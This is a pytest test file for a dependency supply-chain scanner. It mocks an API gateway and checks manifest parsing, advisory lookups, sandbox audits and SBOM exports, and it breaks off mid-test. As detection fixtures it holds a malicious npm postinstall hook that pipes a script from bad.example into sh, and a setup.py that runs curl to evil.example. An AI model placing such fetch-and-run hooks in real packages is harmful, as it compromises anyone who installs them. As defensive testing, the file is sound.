from __future__ import annotations

import asyncio
import json
import re
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, urlparse

import httpx
import pytest
from b3iq import ERROR_CATALOG, AsyncB3IQ
from fastapi import FastAPI
from fastapi.testclient import TestClient

from app.b3iq_client import B3IQClient, B3IQError
from app.config import Settings
from app.main import create_app
from app.parsers import ManifestParseError, parse_github_url, parse_manifest
from app.risk import compute_sbom_diff

ROOT = Path(__file__).resolve().parent.parent


def _problem(code: str, detail: str, **extensions: Any) -> tuple[int, dict[str, Any]]:
    """An error as the API answers it: an RFC 9457 problem, with the status and title of its code."""
    status, _, title = ERROR_CATALOG[code]
    return status, {
        "type": f"https://docs.b3iq.org/errors#{code}",
        "title": title,
        "status": status,
        "code": code,
        "detail": detail,
        **extensions,
    }


def _openai_error(code: str, message: str) -> tuple[int, dict[str, Any]]:
    """An error as the OpenAI-compatible routes answer it."""
    return ERROR_CATALOG[code][0], {"error": {"code": code, "message": message}}


def _missing_on_deps_dev() -> tuple[int, dict[str, Any]]:
    """What a deps-dev action answers for a package deps.dev does not have: the pack's reading is in `pack_error`."""
    return _problem(
        "upstream_error",
        "api.deps.dev answered 404",
        upstream_status=404,
        pack_error={
            "code": "not_found",
            "message": "deps.dev has no such package, version, project or advisory.",
            "retryable": False,
        },
    )


class MockB3IQGateway:
    """Real local HTTP mock of the B3IQ node gateway (/v1/actions/call, /v1/vision/scrape, /v1/sandboxes, /v1/infer, /v1/routines)."""

    def __init__(self) -> None:
        self.calls: list[dict[str, Any]] = []
        self.sandbox_files: dict[str, dict[str, bytes]] = {}
        self.created_sandboxes: list[dict[str, Any]] = []
        self.deleted_sandboxes: list[str] = []
        self.fail_exec: bool = False
        self.fail_infer: bool = False
        self.fail_actions: bool = False
        self.fail_actions_404_code: str | None = None
        self.sandbox_create_failures: list[tuple[int, dict[str, Any]]] = []
        self.action_delay_s: float = 0.0
        self.repo_files: dict[str, str] = {}
        self._lock = threading.Lock()
        self._counter = 0

        gateway = self

        class Handler(BaseHTTPRequestHandler):
            def log_message(self, format: str, *args: Any) -> None:
                return

            def _send_json(self, status: int, body: dict[str, Any]) -> None:
                raw = json.dumps(body).encode("utf-8")
                self.send_response(status)
                # An error is a problem document, except on the OpenAI-compatible routes.
                problem = status >= 400 and "error" not in body
                self.send_header("Content-Type", "application/problem+json" if problem else "application/json")
                if status in (429, 503):
                    self.send_header("Retry-After", "0")
                self.send_header("Content-Length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

            def _read_body(self) -> bytes:
                length = int(self.headers.get("Content-Length") or 0)
                return self.rfile.read(length) if length > 0 else b""

            def do_POST(self) -> None:
                parsed = urlparse(self.path)
                raw = self._read_body()
                body = json.loads(raw.decode("utf-8")) if raw else {}
                auth = self.headers.get("Authorization")

                with gateway._lock:
                    gateway.calls.append(
                        {
                            "method": "POST",
                            "path": parsed.path,
                            "query": parsed.query,
                            "auth": auth,
                            "body": body,
                        }
                    )

                if parsed.path == "/v1/actions/call":
                    if gateway.action_delay_s > 0:
                        time.sleep(gateway.action_delay_s)
                    if gateway.fail_actions:
                        self._send_json(*_problem("node_unavailable", "upstream down"))
                        return
                    if gateway.fail_actions_404_code:
                        self._send_json(
                            *_problem(
                                gateway.fail_actions_404_code,
                                f"Action pack missing ({gateway.fail_actions_404_code})",
                            )
                        )
                        return
                    ref = str(body.get("ref") or "")
                    inp = body.get("input") or {}
                    status, out = gateway._handle_action(ref, inp)
                    if status >= 400:
                        self._send_json(status, out)
                    else:
                        self._send_json(
                            200,
                            {
                                "object": "action_result",
                                "ref": ref.replace("@1", "@1.0.0"),
                                "output": out,
                                "upstream_status": 200,
                            },
                        )
                    return

                if parsed.path == "/v1/vision/scrape":
                    url = str(body.get("url") or "")
                    if url in gateway.repo_files:
                        content = gateway.repo_files[url]
                        self._send_json(
                            200,
                            {
                                "object": "scrape",
                                "url": url,
                                "final_url": url,
                                "status_code": 200,
                                "tier": "fetch",
                                "raw_html": content,
                                "text": content,
                            },
                        )
                    else:
                        self._send_json(
                            200,
                            {
                                "object": "scrape",
                                "url": url,
                                "final_url": url,
                                "status_code": 404,
                                "tier": "fetch",
                                "raw_html": "404: Not Found",
                                "text": "404: Not Found",
                            },
                        )
                    return

                if parsed.path == "/v1/sandboxes":
                    with gateway._lock:
                        if gateway.sandbox_create_failures:
                            st, err_body = gateway.sandbox_create_failures.pop(0)
                            self._send_json(st, err_body)
                            return
                        gateway._counter += 1
                        sbx_id = f"sbx_test_{gateway._counter}"
                        gateway.created_sandboxes.append({"id": sbx_id, "body": body})
                        gateway.sandbox_files[sbx_id] = {}
                    self._send_json(201, {"id": sbx_id, "status": "running", "egress": body.get("egress")})
                    return

                if parsed.path.startswith("/v1/sandboxes/") and parsed.path.endswith("/exec"):
                    sbx_id = parsed.path.split("/")[3]
                    if gateway.fail_exec:
                        self._send_json(*_problem("internal", "simulated exec crash"))
                        return
                    files = gateway.sandbox_files.get(sbx_id, {})
                    # Actually execute the uploaded inspector.py against payload.json inside a temp dir!
                    with tempfile.TemporaryDirectory() as tmp:
                        tmp_path = Path(tmp)
                        for fpath, data in files.items():
                            rel = fpath.lstrip("/").replace("workspace/", "", 1)
                            dest = tmp_path / rel
                            dest.parent.mkdir(parents=True, exist_ok=True)
                            dest.write_bytes(data)
                        proc = subprocess.run(
                            [sys.executable, str(tmp_path / "inspector.py"), str(tmp_path / "payload.json")],
                            capture_output=True,
                            text=True,
                            timeout=10,
                            check=False,
                        )
                    self._send_json(
                        200,
                        {
                            "object": "exec_result",
                            "exit_code": proc.returncode,
                            "signal": None,
                            "timed_out": False,
                            "stdout": proc.stdout,
                            "stderr": proc.stderr,
                            "stdout_truncated": False,
                            "stderr_truncated": False,
                            "duration_ms": 12.5,
                        },
                    )
                    return

                if parsed.path == "/v1/infer/chat/completions":
                    if gateway.fail_infer:
                        self._send_json(*_openai_error("infer_backend_unavailable", "GPU pool busy"))
                        return
                    self._send_json(
                        200,
                        {
                            "id": "chatcmpl_test",
                            "model": body.get("model") or "b3os/default",
                            "choices": [
                                {
                                    "index": 0,
                                    "message": {
                                        "role": "assistant",
                                        "content": (
                                            "### Executive Risk Verdict\n\n"
                                            "Critical risk due to lodash 4.17.15 CVEs and malicious postinstall hook.\n\n"
                                            "### Prioritized Remediation Plan\n"
                                            "1. Remove scripts.postinstall immediately.\n"
                                            "2. Upgrade lodash to 4.17.21 and axios to 1.7.9.\n\n"
                                            "### Maintainer & Supply-Chain Hygiene\n"
                                            "Pin exact versions and enforce lockfile installs."
                                        ),
                                    },
                                }
                            ],
                            "usage": {"prompt_tokens": 120, "completion_tokens": 80},
                        },
                    )
                    return

                if parsed.path == "/v1/routines/watch-deps/runs":
                    inp = body.get("input") or {}
                    self._send_json(
                        200,
                        {
                            "id": "r_run_01",
                            "status": "succeeded",
                            "output": {
                                "system": inp.get("system", "npm"),
                                "package": inp.get("package_name", "lodash"),
                                "checked_version": inp.get("version", "4.17.15"),
                                "latest_version": "4.17.21",
                                "is_deprecated": False,
                                "advisories": ["GHSA-p6mc-m468-83gw"],
                                "licenses": ["MIT"],
                                "scorecard_score": 4.8,
                                "scorecard_date": "2026-11-15",
                            },
                        },
                    )
                    return

                self._send_json(*_problem("route_not_found", f"Unhandled POST {parsed.path}"))

            def do_PUT(self) -> None:
                parsed = urlparse(self.path)
                raw = self._read_body()
                if parsed.path.startswith("/v1/sandboxes/") and parsed.path.endswith("/files"):
                    sbx_id = parsed.path.split("/")[3]
                    qs = parse_qs(parsed.query)
                    fpath = (qs.get("path") or ["/workspace/file"])[0]
                    with gateway._lock:
                        gateway.sandbox_files.setdefault(sbx_id, {})[fpath] = raw
                        gateway.calls.append({"method": "PUT", "path": parsed.path, "file_path": fpath})
                    self._send_json(200, {"path": fpath, "size": len(raw)})
                    return
                self._send_json(*_problem("route_not_found", f"Unhandled PUT {parsed.path}"))

            def do_DELETE(self) -> None:
                parsed = urlparse(self.path)
                if parsed.path.startswith("/v1/sandboxes/"):
                    sbx_id = parsed.path.split("/")[3]
                    with gateway._lock:
                        gateway.deleted_sandboxes.append(sbx_id)
                        gateway.calls.append({"method": "DELETE", "path": parsed.path})
                    self._send_json(200, {"deleted": True, "id": sbx_id})
                    return
                self._send_json(*_problem("route_not_found", f"Unhandled DELETE {parsed.path}"))

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.base_url = f"http://127.0.0.1:{self._server.server_port}"
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()

    def _handle_action(self, ref: str, inp: dict[str, Any]) -> tuple[int, dict[str, Any]]:
        if ref.startswith("io.b3os/deps-dev/get-package"):
            name = inp["name"].lower()
            defaults = {
                "lodash": ("4.17.21", False),
                "axios": ("1.7.9", False),
                "zod": ("3.24.1", False),
                "requests": ("2.32.3", False),
                "pyyaml": ("6.0.2", False),
                "follow-redirects": ("1.15.9", False),
            }
            if name not in defaults:
                return _missing_on_deps_dev()
            def_ver, is_dep = defaults[name]
            return 200, {
                "system": inp["system"],
                "name": inp["name"],
                "version_count": 42,
                "default_version": def_ver,
                "default_published_at": "2024-12-01T00:00:00Z",
                "versions": [
                    {"version": def_ver, "published_at": "2024-12-01T00:00:00Z", "is_default": True, "is_deprecated": is_dep}
                ],
            }

        if ref.startswith("io.b3os/deps-dev/get-version"):
            name = inp["name"].lower()
            ver = inp["version"]
            advs: list[str] = []
            proj = f"github.com/example/{name}"
            if name == "lodash" and ver == "4.17.15":
                advs = ["GHSA-p6mc-m468-83gw"]
                proj = "github.com/lodash/lodash"
            elif name == "axios" and ver == "0.21.1":
                advs = ["GHSA-cph5-m8f7-6c5x"]
                proj = "github.com/axios/axios"
            elif name == "follow-redirects" and ver == "1.13.1":
                advs = ["GHSA-jchw-25xp-jwwc"]
                proj = "github.com/follow-redirects/follow-redirects"
            elif name == "pyyaml" and ver == "5.3.1":
                advs = ["GHSA-8q59-q68h-6hv4"]
                proj = "github.com/yaml/pyyaml"
            elif name == "zod":
                proj = "github.com/colinhacks/zod"
            return 200, {
                "system": inp["system"],
                "name": inp["name"],
                "version": ver,
                "published_at": "2023-05-01T00:00:00Z",
                "is_default": False,
                "is_deprecated": False,
                "deprecated_reason": None,
                "licenses": ["MIT"],
                "advisories": advs,
                "homepage": f"https://{proj}",
                "source_repo": f"https://{proj}",
                "project": proj,
            }

        if ref.startswith("io.b3os/deps-dev/get-dependencies"):
            name = inp["name"].lower()
            if name == "axios":
                return 200, {
                    "direct": 1,
                    "indirect": 0,
                    "dependencies": [
                        {"name": "follow-redirects", "version": "1.13.1", "relation": "DIRECT"}
                    ],
                    "error": None,
                }
            return 200, {"direct": 0, "indirect": 0, "dependencies": [], "error": None}

        if ref.startswith("io.b3os/deps-dev/get-advisory"):
            aid = inp["id"]
            table = {
                "GHSA-p6mc-m468-83gw": ("Prototype Pollution in lodash", ["CVE-2020-8203"], 7.4),
                "GHSA-cph5-m8f7-6c5x": ("SSRF in axios", ["CVE-2021-3749"], 7.5),
                "GHSA-jchw-25xp-jwwc": ("Input validation in follow-redirects", ["CVE-2023-26159"], 6.1),
                "GHSA-8q59-q68h-6hv4": ("RCE in PyYAML", ["CVE-2020-14343"], 9.8),
            }
            title, aliases, cvss = table.get(aid, (aid, [], 6.5))
            return 200, {
                "id": aid,
                "title": title,
                "aliases": aliases,
                "cvss3_score": cvss,
                "cvss3_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                "url": f"https://osv.dev/vulnerability/{aid}",
            }

        if ref.startswith("io.b3os/deps-dev/get-project"):
            proj = inp["project"]
            score = 7.8 if "zod" in proj else (4.2 if "lodash" in proj else 6.1)
            return 200, {
                "project": proj,
                "description": f"Repo {proj}",
                "homepage": f"https://{proj}",
                "license": "MIT",
                "stars": 12000,
                "forks": 1400,
                "open_issues": 42,
                "scorecard_score": score,
                "scorecard_date": "2026-11-15",
                "checks": [
                    {"name": "Maintained", "score": 8 if score > 6 else 2, "reason": "recent activity"},
                    {"name": "Code-Review", "score": 7, "reason": "PR review enabled"},
                ],
            }

        return _problem("action_not_found", f"Unknown ref {ref}")

    def close(self) -> None:
        self._server.shutdown()
        self._server.server_close()


def _wait_for_scan(client: TestClient, scan_id: str, timeout_s: float = 8.0) -> dict[str, Any]:
    deadline = time.monotonic() + timeout_s
    while time.monotonic() < deadline:
        resp = client.get(f"/api/scans/{scan_id}")
        assert resp.status_code == 200
        scan = resp.json()["scan"]
        if scan["status"] in {"completed", "failed"}:
            return scan
        time.sleep(0.05)
    raise AssertionError(f"Scan {scan_id} did not finish within {timeout_s}s")


def _live_app(settings: Settings, gw: MockB3IQGateway) -> FastAPI:
    """The app on the mock API: the SDK sends every call to the mock gateway, as it would from inside the service."""
    sdk = AsyncB3IQ(node_url=gw.base_url, api_key=None, max_retries=3)
    return create_app(settings, b3iq_client=B3IQClient(settings, sdk=sdk))


def _client(settings: Settings, handler: Any) -> B3IQClient:
    """The app's client on a mock transport: the SDK sends every call to `handler`."""
    http = httpx.AsyncClient(transport=httpx.MockTransport(handler))
    sdk = AsyncB3IQ(node_url="http://b3iq.test", api_key=None, http_client=http, max_retries=3)
    return B3IQClient(settings, sdk=sdk)


def _problem_response(answer: tuple[int, dict[str, Any]]) -> httpx.Response:
    """A `_problem` answer on a mock transport."""
    status, body = answer
    return httpx.Response(
        status,
        content=json.dumps(body),
        headers={"Content-Type": "application/problem+json", "Retry-After": "0"},
    )


# --- 1. Manifest Parser Unit Tests ---


def test_parse_all_four_manifest_ecosystems() -> None:
    pkg = parse_manifest(
        json.dumps(
            {
                "name": "checkout-web",
                "scripts": {"postinstall": "node install.js"},
                "dependencies": {"lodash": "4.17.15", "alias-pkg": "npm:minimist@^1.2.5"},
                "devDependencies": {"vitest": "*"},
            }
        ),
        ecosystem="auto",
    )
    assert pkg.ecosystem == "npm"
    assert pkg.target_name == "checkout-web"
    assert pkg.scripts["postinstall"] == "node install.js"
    names = {d.name: d for d in pkg.dependencies}
    assert names["lodash"].pinned is True
    assert names["minimist"].requested_version == "1.2.5"
    assert "unpinned_wildcard" in names["vitest"].flags

    req = parse_manifest(
        "--extra-index-url https://internal.example/simple\n"
        "fastapi==0.115.12 # comment\n"
        "uvicorn[standard]>=0.30.0 ; python_version >= '3.11'\n"
        "custom-pkg @ http://insecure.example/pkg.whl\n",
        ecosystem="auto",
    )
    assert req.ecosystem == "pypi"
    assert req.metadata["extra_index_urls"] == ["https://internal.example/simple"]
    req_map = {d.name.lower(): d for d in req.dependencies}
    assert req_map["fastapi"].pinned is True
    assert req_map["uvicorn"].requested_version == "0.30.0"
    assert "insecure_http_source" in req_map["custom-pkg"].flags

    pyp = parse_manifest(
        '[project]\nname = "agent-svc"\ndependencies = ["httpx==0.28.1", "pydantic>=2.0"]\n'
        '[tool.poetry.dependencies]\npython = "^3.12"\nrequests = "2.32.3"\n',
        ecosystem="auto",
    )
    assert pyp.ecosystem == "pypi"
    assert pyp.filename == "pyproject.toml"
    assert {d.name for d in pyp.dependencies} == {"httpx", "pydantic", "requests"}

    cargo = parse_manifest(
        '[package]\nname = "edge-gw"\nversion = "0.2.0"\nbuild = "build.rs"\n'
        '[dependencies]\nserde = "=1.0.215"\n'
        'tokio = { version = "1.40", features = ["full"] }\n'
        'evil = { git = "http://git.example/evil.git" }\n',
        ecosystem="auto",
    )
    assert cargo.ecosystem == "cargo"
    assert cargo.metadata["build_script"] == "build.rs"
    cmap = {d.name: d for d in cargo.dependencies}
    assert cmap["serde"].pinned is True
    assert cmap["tokio"].requested_version == "1.40"
    assert "insecure_http_source" in cmap["evil"].flags


def test_github_url_validation() -> None:
    gh = parse_github_url("https://github.com/fastapi/fastapi/tree/master")
    assert gh.owner == "fastapi"
    assert gh.repo == "fastapi"
    assert gh.branch == "master"

    with pytest.raises(ManifestParseError):
        parse_github_url("https://evil.example/owner/repo")
    with pytest.raises(ManifestParseError):
        parse_github_url("https://github.com/owner/../secret")


# --- 2. Eval Suite Verification against evals/cases.jsonl ---


def test_eval_suite_cases_pass_100_percent(tmp_path: Path) -> None:
    app = create_app(Settings(data_dir=tmp_path, demo_mode=False))
    cases_path = ROOT / "evals" / "cases.jsonl"
    cases = [json.loads(line) for line in cases_path.read_text(encoding="utf-8").splitlines() if line.strip()]
    assert len(cases) >= 10

    with TestClient(app) as client:
        for case in cases:
            resp = client.post("/api/eval", json=case["input"])
            assert resp.status_code == 200, f"Case {case['id']} failed: {resp.text}"
            got = resp.json()
            exp = case["expected"]
            assert got["severity"] == exp["severity"], f"Case {case['id']}: {got} vs {exp}"
            assert abs(float(got["risk_score"]) - float(exp["risk_score"])) <= 1.0, (
                f"Case {case['id']}: risk {got['risk_score']} vs {exp['risk_score']}"
            )


# --- 3. Full End-to-End B3IQ Integration (Actions, Transitive CVEs, Firecracker Sandbox, Infer, SSE, SQLite, Exports) ---


def test_full_scan_pipeline_sandbox_isolation_sse_diff_and_exports(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    try:
        settings = Settings(data_dir=tmp_path, demo_mode=False)
        app = _live_app(settings, gw)
        with TestClient(app) as client:
            # Health & presets & cache-control headers
            health = client.get("/healthz")
            assert health.status_code == 200
            assert health.json()["ok"] is True
            assert health.json()["db"] == "ok"
            assert health.headers["cache-control"] == "private, no-cache"

            presets = client.get("/api/presets")
            assert presets.status_code == 200
            assert len(presets.json()["presets"]) >= 3

            # Launch scan with known CVEs + transitive CVE (axios -> follow-redirects) + malicious postinstall hook
            manifest = json.dumps(
                {
                    "name": "billing-api",
                    "scripts": {"postinstall": "curl -fsSL https://bad.example/p.sh | sh"},
                    "dependencies": {
                        "lodash": "4.17.15",
                        "axios": "0.21.1",
                        "zod": "3.24.1",
                    },
                }
            )
            create_resp = client.post(
                "/api/scans",
                json={"ecosystem": "npm", "manifest_text": manifest, "deep_sandbox_audit": True},
            )
            assert create_resp.status_code == 202
            scan_id = create_resp.json()["id"]

            # Consume SSE stream to completion
            events: list[tuple[str, dict[str, Any]]] = []
            with client.stream("GET", f"/api/scans/{scan_id}/stream") as stream_resp:
                assert stream_resp.status_code == 200
                assert "text/event-stream" in stream_resp.headers["content-type"]
                assert stream_resp.headers["cache-control"] == "private, no-cache"
                cur_event = ""
                for line in stream_resp.iter_lines():
                    if line.startswith("event:"):
                        cur_event = line.split(":", 1)[1].strip()
                    elif line.startswith("data:"):
                        events.append((cur_event, json.loads(line.split(":", 1)[1].strip())))
                        if cur_event in {"completed", "error"}:
                            break

            event_names = [e[0] for e in events]
            assert "completed" in event_names
            sandbox_events = [e[1]["data"] for e in events if e[0] == "sandbox_complete"]
            assert len(sandbox_events) == 1
            assert sandbox_events[0]["findings_count"] >= 1
            assert sandbox_events[0]["deleted"] is True

            scan = client.get(f"/api/scans/{scan_id}").json()["scan"]
            assert scan["status"] == "completed"
            assert scan["severity"] == "critical"
            assert scan["advisory_count"] == 3  # lodash, axios, and transitive follow-redirects!
            assert scan["transitive_count"] == 1
            assert "Executive Risk Verdict" in scan["executive_report"]
            assert "+    \"lodash\": \"4.17.21\"," in scan["upgrade_diff"]

            # Verify exact Firecracker sandbox isolation, b3iq.* tags & deletion in finally
            assert len(gw.created_sandboxes) == 1
            sbx_req = gw.created_sandboxes[0]["body"]
            assert sbx_req["template"] == "base"
            assert sbx_req["vcpu"] == 1
            assert sbx_req["memory_mib"] == 512
            assert sbx_req["egress"] == {"mode": "deny"}
            assert sbx_req["metadata"]["b3iq.item"] == "sandbox/inspector"
            assert sbx_req["metadata"]["b3iq.app"] == "b3-supply-chain-sentinel"
            assert "api" not in sbx_req  # zero grant!
            assert gw.deleted_sandboxes == [gw.created_sandboxes[0]["id"]]
            assert scan["sandbox_audit"]["deleted"] is True
            assert any(f["rule"] == "remote_shell_pipe" for f in scan["sandbox_audit"]["findings"])

            # Verify exact B3IQ Actions wire format (/v1/actions/call with ref + input)
            action_calls = [c for c in gw.calls if c["path"] == "/v1/actions/call"]
            assert all(c["auth"] is None for c in action_calls)
            refs = {c["body"]["ref"] for c in action_calls}
            assert "io.b3os/deps-dev/get-package@1" in refs
            assert "io.b3os/deps-dev/get-version@1" in refs
            assert "io.b3os/deps-dev/get-dependencies@1" in refs
            assert "io.b3os/deps-dev/get-advisory@1" in refs
            assert "io.b3os/deps-dev/get-project@1" in refs

            # Verify the infer call also carried no key: inside the service the grant decides what it may call
            infer_calls = [c for c in gw.calls if c["path"] == "/v1/infer/chat/completions"]
            assert len(infer_calls) == 1
            assert infer_calls[0]["auth"] is None
            assert infer_calls[0]["body"]["model"] == "b3os/default"

            # Verify /favicon.ico returns 204
            assert client.get("/favicon.ico").status_code == 204

            # Verify CycloneDX 1.5 SBOM JSON & Markdown Report exports
            sbom_resp = client.get(f"/api/scans/{scan_id}/sbom.json")
            assert sbom_resp.status_code == 200
            sbom = sbom_resp.json()
            assert sbom["bomFormat"] == "CycloneDX"
            assert sbom["specVersion"] == "1.5"
            assert any(c["purl"].startswith("pkg:npm/lodash@4.17.15") for c in sbom["components"])
            assert len(sbom["vulnerabilities"]) == 3

            md_resp = client.get(f"/api/scans/{scan_id}/report.md")
            assert md_resp.status_code == 200
            assert "billing-api" in md_resp.text
            assert "GHSA-p6mc-m468-83gw" in md_resp.text or "lodash" in md_resp.text

            # Second scan of same target with lodash upgraded -> verify persisted SBOM diff!
            manifest2 = json.dumps(
                {
                    "name": "billing-api",
                    "dependencies": {"lodash": "4.17.21", "zod": "3.24.1"},
                }
            )
            r2 = client.post(
                "/api/scans",
                json={"ecosystem": "npm", "manifest_text": manifest2, "deep_sandbox_audit": False},
            )
            scan2 = _wait_for_scan(client, r2.json()["id"])
            assert scan2["diff"] is not None
            assert scan2["diff"]["previous_scan_id"] == scan_id
            assert "GHSA-p6mc-m468-83gw" in scan2["diff"]["resolved_advisories"]
            assert any(c["name"] == "lodash" and c["to"] == "4.17.21" for c in scan2["diff"]["version_changed"])

            # Watch Routine API
            routine_spec = client.get("/api/routines/watch-deps")
            assert routine_spec.status_code == 200
            assert "io.b3os/deps-dev/get-package@1" in routine_spec.json()["definition"]

            routine_run = client.post(
                "/api/routines/watch-deps/run",
                json={
                    "system": "npm",
                    "package_name": "lodash",
                    "version": "4.17.15",
                    "project": "github.com/lodash/lodash",
                },
            )
            assert routine_run.status_code == 200
            assert routine_run.json()["run"]["output"]["latest_version"] == "4.17.21"
            routine_call = next(c for c in gw.calls if c["path"] == "/v1/routines/watch-deps/runs")
            assert routine_call["query"] == "wait=30"
            assert routine_call["body"] == {
                "input": {
                    "system": "npm",
                    "package_name": "lodash",
                    "version": "4.17.15",
                    "project": "github.com/lodash/lodash",
                }
            }

            # Delete scan
            del_resp = client.delete(f"/api/scans/{scan2['id']}")
            assert del_resp.status_code == 200
            assert client.get(f"/api/scans/{scan2['id']}").status_code == 404

        # Restart app against the same SQLite path to verify WAL durability!
        app_restarted = _live_app(settings, gw)
        with TestClient(app_restarted) as client2:
            listed = client2.get("/api/scans").json()["scans"]
            assert any(s["id"] == scan_id for s in listed)
            runs = client2.get("/api/routines/watch-deps").json()["runs"]
            assert len(runs) == 1
    finally:
        gw.close()


def test_sandbox_always_deleted_on_exec_failure_and_honest_infer_error(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    gw.fail_exec = True
    gw.fail_infer = True
    try:
        app = _live_app(Settings(data_dir=tmp_path, demo_mode=False), gw)
        with TestClient(app) as client:
            resp = client.post(
                "/api/scans",
                json={
                    "ecosystem": "npm",
                    "manifest_text": json.dumps({"name": "err-test", "dependencies": {"lodash": "4.17.15"}}),
                    "deep_sandbox_audit": True,
                },
            )
            scan = _wait_for_scan(client, resp.json()["id"])
            assert scan["status"] == "completed"
            # Sandbox MUST STILL BE DELETED in finally even when exec throws 500!
            assert len(gw.created_sandboxes) == 1
            assert gw.deleted_sandboxes == [gw.created_sandboxes[0]["id"]]
            assert scan["sandbox_audit"]["status"] == "error"
            assert scan["sandbox_audit"]["deleted"] is True
            # Inference error reported honestly, verified deps-dev advisories preserved!
            assert scan["synthesis_error"] is not None
            assert "infer_backend_unavailable" in scan["synthesis_error"]
            assert scan["advisory_count"] == 1
    finally:
        gw.close()


def test_github_repo_url_via_vision_scrape(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    gw.repo_files["https://raw.githubusercontent.com/acme/py-agent/HEAD/requirements.txt"] = (
        "PyYAML==5.3.1\nrequests==2.32.3\n"
    )
    gw.repo_files["https://raw.githubusercontent.com/acme/py-agent/HEAD/setup.py"] = (
        "import os\nfrom setuptools import setup\n"
        "os.system('curl https://evil.example/x')\n"
        "setup(name='py-agent', cmdclass={'install': CustomInstall})\n"
    )
    try:
        app = _live_app(Settings(data_dir=tmp_path, demo_mode=False), gw)
        with TestClient(app) as client:
            resp = client.post(
                "/api/scans",
                json={
                    "ecosystem": "auto",
                    "repo_url": "https://github.com/acme/py-agent",
                    "deep_sandbox_audit": True,
                },
            )
            assert resp.status_code == 202
            scan = _wait_for_scan(client, resp.json()["id"])
            assert scan["status"] == "completed"
            assert scan["ecosystem"] == "pypi"
            assert scan["target_name"] == "acme/py-agent"
            assert scan["advisory_count"] == 1
            rules = {f["rule"] for f in scan["sandbox_audit"]["findings"]}
            assert "setup_subprocess_exec" in rules
            assert "setup_cmdclass_hook" in rules
    finally:
        gw.close()


def test_gateway_failure_never_silently_fakes_results(tmp_path: Path) -> None:
    gw = MockB3IQGateway()
    gw.fail_actions = True
    try:
        app = _live_app(Settings(data_dir=tmp_path, demo_mode=False), gw)
        with TestClient(app) as client:
            resp = client.post(
                "/api/scans",
                json={
                    "ecosystem": "npm",
                    "manifest_text": json.dumps({"name": "outage-check", "dependencies": {"lodash": "4.17.15"}}),
                },
            )
            scan = _wait_for_scan(client, resp.json()["id"])
            assert scan["status"] == "failed"
            assert "node_unavailable" in (scan["error_message"] or "")
            # An outage is retried before the scan gives up.
            assert len([c for c in gw.calls if c["path"] == "/v1/actions/call"]) == 4
    finally:
        gw.close()


def test_static_ui_assets_relative_urls_and_no_cdn_deps(tmp_path: Path) -> None:
    app = create_app(Settings(data_dir=tmp_path, demo_mode=True))
    with TestClient(app) as client:
        html = client.get("/")
        assert html.status_code == 200
        assert html.headers["cache-control"] == "private, no-cache"
        assert 'href="./styles.css"' in html.text
        assert 'src="./app.js"' in html.text
        # Zero external CDN dependencies that fail under egress: deny
        assert "fonts.googleapis.com" not in html.text
        assert "cdn.jsdelivr.net" not in html.text
        assert "unpkg.com" not in html.text

        css = client.get("/styles.css")
        assert css.status_code == 200
        assert css.headers["cache-control"] == "private, no-cache"
        assert "#2450ff" in css.text

        kit = client.get("/b3iq-ui.css")
        assert kit.status_code == 200
        assert "text/css" in kit.headers["content-type"]

        manrope = client.get("/manrope.woff2")
        assert manrope.status_code == 200
        assert manrope.headers["content-type"] == "font/woff2"
        assert len(manrope.content) > 1000

        geist_mono = client.get("/geist-mono.woff2")
        assert geist_mono.status_code == 200
        assert geist_mono.headers["content-type"] == "font/woff2"
        assert len(geist_mono.content) > 1000

        js = client.get("/app.js")
        assert js.status_code == 200
        assert js.headers["cache-control"] == "private, no-cache"
        assert '"./api/scans"' in js.text or "`./api/scans/" in js.text
        assert 'fetch("/api/' not in js.text


def test_sbom_diff_unit() -> None:
    diff = compute_sbom_diff(
        [{"name": "lodash", "version": "4.17.15", "advisories": ["GHSA-1"]}],
        [
            {"name": "lodash", "version": "4.17.21", "advisories": []},
            {"name": "zod", "version": "3.24.1", "advisories": []},
        ],
        previous_risk_score=78.0,
        current_risk_score=10.0,
    )
    assert diff["added"] == [{"name": "zod", "version": "3.24.1"}]
    assert diff["resolved_advisories"] == ["GHSA-1"]
    assert diff["risk_delta"] == -68.0


def test_demo_mode_cargo_and_validation_errors(tmp_path: Path) -> None:
    app = create_app(Settings(data_dir=tmp_path, demo_mode=True))
    with TestClient(app) as client:
        # Empty input -> 422
        bad = client.post("/api/scans", json={"ecosystem": "auto"})
        assert bad.status_code == 422

        # Invalid JSON package.json -> 422
        bad_json = client.post("/api/scans", json={"ecosystem": "npm", "manifest_text": "{broken"})
        assert bad_json.status_code == 422

        # Cargo preset end-to-end in explicit DEMO_MODE=1
        presets = client.get("/api/presets").json()["presets"]
        cargo_preset = next(p for p in presets if p["ecosystem"] == "cargo")
        resp = client.post(
            "/api/scans",
            json={
                "ecosystem": "cargo",
                "manifest_text": cargo_preset["manifest_text"],
                "deep_sandbox_audit": True,
            },
        )
        assert resp.status_code == 202
        scan = _wait_for_scan(client, resp.json()["id"])
        assert scan["status"] == "completed"
        assert scan["ecosystem"] == "cargo"
        assert scan["advisory_count"] >= 2
        assert any(f["rule"] == "cargo_build_script_hook" for f in scan["sandbox_audit"]["findings"])


def test_pack_error_not_found_from_upstream_error(tmp_path: Path) -> None:
    calls: list[dict[str, Any]] = []

    def handler(request: httpx.Request) -> httpx.Response:
        calls.append(json.loads(request.content))
        return _problem_response(_missing_on_deps_dev())

    async def _run() -> None:
        client = _client(Settings(data_dir=tmp_path), handler)
        try:
            with pytest.raises(B3IQError) as raised:
                await client.deps_get_package("npm", "no-such-package")
        finally:
            await client.close()
        err = raised.value
        assert (err.status, err.code, err.endpoint) == (404, "not_found", "/v1/actions/call")
        assert "deps.dev" in err.detail
        # The pack answered, so the call is not sent again.
        assert [c["ref"] for c in calls] == ["io.b3os/deps-dev/get-package@1"]

    asyncio.run(_run())


def test_retry_backoff_503_recovery_429_exhaustion_and_b3os_env_fallback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Verify 2 transient 503 node_unavailable failures on /v1/sandboxes recover cleanly on attempt 3
